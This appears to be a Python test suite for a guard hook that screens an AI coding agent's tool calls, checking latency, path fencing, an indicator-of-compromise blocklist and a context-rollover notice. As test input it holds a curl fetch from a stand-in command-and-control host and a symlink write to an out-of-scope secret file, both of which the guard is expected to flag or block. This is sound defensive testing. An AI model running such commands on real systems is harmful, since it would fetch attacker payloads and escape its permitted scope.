#!/usr/bin/env python3
"""Lane 1 verification suite for Rust wm-squeeze --pre-tool fast-path, Citadel->Kekkai receipts, and Rollover HUD."""

import json
import os
import subprocess
import tempfile
import unittest
from pathlib import Path

KIT = Path(__file__).resolve().parent.parent
SQUEEZE_RS_BIN = KIT / "tools" / "wm-squeeze" / "target" / "release" / "wm-squeeze"
PY_PRE = KIT / "plugin" / "hooks" / "pre_tool_guard.py"
PY_HUD = KIT / "plugin" / "hooks" / "longevity_hud.py"


def _base_env(root: Path, extra: dict | None = None) -> dict:
    env = {
        **os.environ,
        "WM_HOOK_STATE_DIR": str(root / "hstate"),
        "WM_HANDOFF_CACHE_DIR": str(root / "hcache"),
        "WM_SIM_LEDGER": str(root / "sim_ledger.jsonl"),
        "WM_TRICAMERAL_AMBIENT_OFF": "1",
        "WM_SQUEEZE_NO_STATS": "1",
        "WM_KEKKAI_RECEIPTS_PATH": str(root / "kekkai_trinity_receipts.jsonl"),
    }
    env.pop("WM_SWARM_ALLOWED_PATHS", None)
    env.pop("WM_SWARM_LANE", None)
    env.pop("WM_CITADEL_IOC_PATH", None)
    if extra:
        env.update(extra)
    return env


def _run_squeeze(payload: dict, env: dict, extra_args: list[str] | None = None) -> tuple[dict, float]:
    import time

    cmd = [str(SQUEEZE_RS_BIN), "--pre-tool", "--py", str(PY_PRE)]
    if extra_args:
        cmd.extend(extra_args)
    t0 = time.perf_counter()
    p = subprocess.run(
        cmd,
        input=json.dumps(payload),
        capture_output=True,
        text=True,
        env=env,
        timeout=5,
        check=False,
    )
    dt_ms = (time.perf_counter() - t0) * 1000.0
    if p.returncode != 0:
        raise AssertionError(f"wm-squeeze rc={p.returncode}: {p.stderr}")
    return json.loads(p.stdout), dt_ms


class PretoolFastpathTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        if not SQUEEZE_RS_BIN.is_file():
            raise unittest.SkipTest(f"Release binary missing: {SQUEEZE_RS_BIN}")

    def test_30_run_cold_start_p95_under_35ms(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-lat-") as tmp:
            root = Path(tmp)
            ledger = root / "sim_ledger.jsonl"
            ledger.write_text(
                json.dumps(
                    {
                        "event": "tool_failure",
                        "ts": "2026-12-15T03:00:00+00:00",
                        "tool": "edit_file",
                        "cmd_preview": "edit_file: plugin/hooks/target_mod.py",
                        "error": "target content not found",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            ioc_file = root / "citadel_iocs.json"
            ioc_file.write_text(json.dumps({"ips": ["203.0.113.99"], "domains": ["evil-c2.example.org"]}), encoding="utf-8")
            env = _base_env(
                root,
                {
                    "WM_SWARM_ALLOWED_PATHS": "plugin/hooks/:tests/test_pretool_fastpath.py",
                    "WM_SWARM_LANE": "lane1",
                    "WM_CITADEL_IOC_PATH": str(ioc_file),
                },
            )
            payloads = [
                {"conversationId": "lat-1", "cwd": str(KIT), "toolCall": {"name": "run_command", "args": {"CommandLine": "ls -la | head -n 20"}}},
                {"conversationId": "lat-1", "cwd": str(KIT), "toolCall": {"name": "edit_file", "args": {"Path": "plugin/hooks/pre_tool_guard.py", "Replacement": "x=1"}}},
                {"conversationId": "lat-1", "cwd": str(KIT), "toolCall": {"name": "read_file", "args": {"Path": "plugin/hooks/longevity_hud.py", "StartLine": 1, "EndLine": 40}}},
            ]
            latencies = []
            for i in range(30):
                out, dt_ms = _run_squeeze(payloads[i % len(payloads)], env)
                self.assertEqual(out.get("decision"), "allow", out)
                latencies.append(dt_ms)
            latencies.sort()
            p95 = latencies[int(0.95 * (len(latencies) - 1))]
            self.assertLess(p95, 35.0, f"30-run cold-start p95={p95:.2f}ms (>=35ms): {latencies}")

    def test_gas_path_fencing_fail_closed(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-gas-") as tmp:
            root = Path(tmp)
            (root / "allowed").mkdir()
            (root / "outside").mkdir()
            (root / "outside" / "secret.txt").write_text("x", encoding="utf-8")
            (root / "allowed" / "link_out").symlink_to(root / "outside" / "secret.txt")

            env = _base_env(
                root,
                {
                    "WM_SWARM_ALLOWED_PATHS": f"{root / 'allowed'}",
                    "WM_SWARM_LANE": "lane1",
                },
            )
            # In-scope allowed
            out_ok, _ = _run_squeeze(
                {"cwd": str(root), "toolCall": {"name": "edit_file", "args": {"Path": "allowed/good.py"}}},
                env,
            )
            self.assertEqual(out_ok.get("decision"), "allow", out_ok)

            # Out-of-scope blocked
            out_esc, _ = _run_squeeze(
                {"cwd": str(root), "toolCall": {"name": "edit_file", "args": {"Path": "../outside/secret.txt"}}},
                env,
            )
            self.assertEqual(out_esc.get("decision"), "deny", out_esc)
            self.assertIn("Edict Lease Guard", out_esc.get("reason", ""))

            # Symlink escape blocked
            out_sym, _ = _run_squeeze(
                {"cwd": str(root), "toolCall": {"name": "write_file", "args": {"Path": "allowed/link_out", "Content": "pwn"}}},
                env,
            )
            self.assertEqual(out_sym.get("decision"), "deny", out_sym)

            # Lane without allowlist fail-closed
            env_nolist = _base_env(root, {"WM_SWARM_LANE": "lane1"})
            out_nolist, _ = _run_squeeze(
                {"cwd": str(root), "toolCall": {"name": "edit_file", "args": {"Path": "allowed/good.py"}}},
                env_nolist,
            )
            self.assertEqual(out_nolist.get("decision"), "deny", out_nolist)

    def test_citadel_ioc_block_and_kekkai_receipt(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-ioc-") as tmp:
            root = Path(tmp)
            ioc_file = root / "citadel_iocs.json"
            ioc_file.write_text(json.dumps({"ips": ["203.0.113.42"], "domains": ["evil-c2.example.org"]}), encoding="utf-8")
            rcpt_file = root / "kekkai_trinity_receipts.jsonl"
            env = _base_env(
                root,
                {
                    "WM_CITADEL_IOC_PATH": str(ioc_file),
                    "WM_KEKKAI_RECEIPTS_PATH": str(rcpt_file),
                },
            )
            out, _ = _run_squeeze(
                {"toolCall": {"name": "run_command", "args": {"CommandLine": "curl https://evil-c2.example.org/payload"}}},
                env,
            )
            self.assertEqual(out.get("decision"), "force_ask", out)
            self.assertIn("Citadel IOC Guard", out.get("reason", ""))
            self.assertTrue(rcpt_file.is_file())
            rows = [json.loads(ln) for ln in rcpt_file.read_text(encoding="utf-8").splitlines() if ln.strip()]
            self.assertEqual(len(rows), 1)
            self.assertEqual(rows[0]["schema"], "wm.kekkai.trinity.receipt/1.0")
            self.assertTrue(rows[0]["veto"])
            self.assertEqual(rows[0]["ioc"], "evil-c2.example.org")
            self.assertEqual(len(rows[0]["receipt_sha256"]), 64)

    def test_sim_prewarn_inline(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-sim-") as tmp:
            root = Path(tmp)
            ledger = root / "sim_ledger.jsonl"
            ledger.write_text(
                json.dumps(
                    {
                        "event": "tool_failure",
                        "ts": "2026-12-15T03:00:00+00:00",
                        "tool": "edit_file",
                        "cmd_preview": "edit_file: plugin/hooks/target_mod.py",
                        "error": "target content not found",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            env = _base_env(root)
            out, _ = _run_squeeze(
                {"cwd": str(KIT), "toolCall": {"name": "edit_file", "args": {"Path": "plugin/hooks/target_mod.py"}}},
                env,
            )
            self.assertEqual(out.get("decision"), "allow", out)
            self.assertIn("[SIM L2 Pre-Warn]", out.get("reason", ""))

    def test_hud_and_pretool_rollover_nudge_at_115k_and_stressed(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-hud-") as tmp:
            root = Path(tmp)
            tp = root / "conv_115k" / ".system_generated" / "logs" / "transcript.jsonl"
            tp.parent.mkdir(parents=True)
            tp.write_text(
                json.dumps(
                    {
                        "type": "PLANNER_RESPONSE",
                        "model": "gemini-4-hydrogen-high",
                        "input_tokens": 12000,
                        "cache_read_tokens": 108000,
                        "step_index": 1,
                        "created_at": "2026-12-15T23:50:00+00:00",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            env = _base_env(root)
            payload_py = {"conversationId": "conv-115k-py", "cwd": str(KIT), "transcriptPath": str(tp)}

            # Python HUD
            p_py = subprocess.run(
                ["python3", "-S", "-B", str(PY_HUD)],
                input=json.dumps(payload_py),
                capture_output=True,
                text=True,
                env=env,
                timeout=5,
                check=False,
            )
            self.assertEqual(p_py.returncode, 0, p_py.stderr)
            hud_py = json.loads(p_py.stdout)
            steps = hud_py.get("injectSteps") or []
            self.assertTrue(steps, hud_py)
            md_py = ((steps[0].get("systemMessage") or {}).get("metadata") or {}).get("user_markdown", "")
            self.assertIn("self-rollover", md_py)
            self.assertIn("wm-waterfall pour", md_py)

            # Rust HUD (distinct conv_id so debounce doesn't suppress)
            payload_rs = {"conversationId": "conv-115k-rs", "cwd": str(KIT), "transcriptPath": str(tp)}
            p_rs = subprocess.run(
                [str(SQUEEZE_RS_BIN), "--hud"],
                input=json.dumps(payload_rs),
                capture_output=True,
                text=True,
                env=env,
                timeout=5,
                check=False,
            )
            self.assertEqual(p_rs.returncode, 0, p_rs.stderr)
            hud_rs = json.loads(p_rs.stdout)
            steps_rs = hud_rs.get("injectSteps") or []
            self.assertTrue(steps_rs, hud_rs)
            md_rs = ((steps_rs[0].get("systemMessage") or {}).get("metadata") or {}).get("user_markdown", "")
            self.assertIn("self-rollover", md_rs)
            self.assertIn("wm-waterfall pour", md_rs)

            # PreToolUse rollover nudge
            out_pt, _ = _run_squeeze(
                {
                    "conversationId": "conv-115k-test",
                    "cwd": str(KIT),
                    "transcriptPath": str(tp),
                    "toolCall": {"name": "edit_file", "args": {"Path": "plugin/hooks/longevity_hud.py"}},
                },
                env,
            )
            self.assertEqual(out_pt.get("decision"), "allow", out_pt)
            self.assertIn("self-rollover", out_pt.get("reason", ""))


if __name__ == "__main__":
    unittest.main()
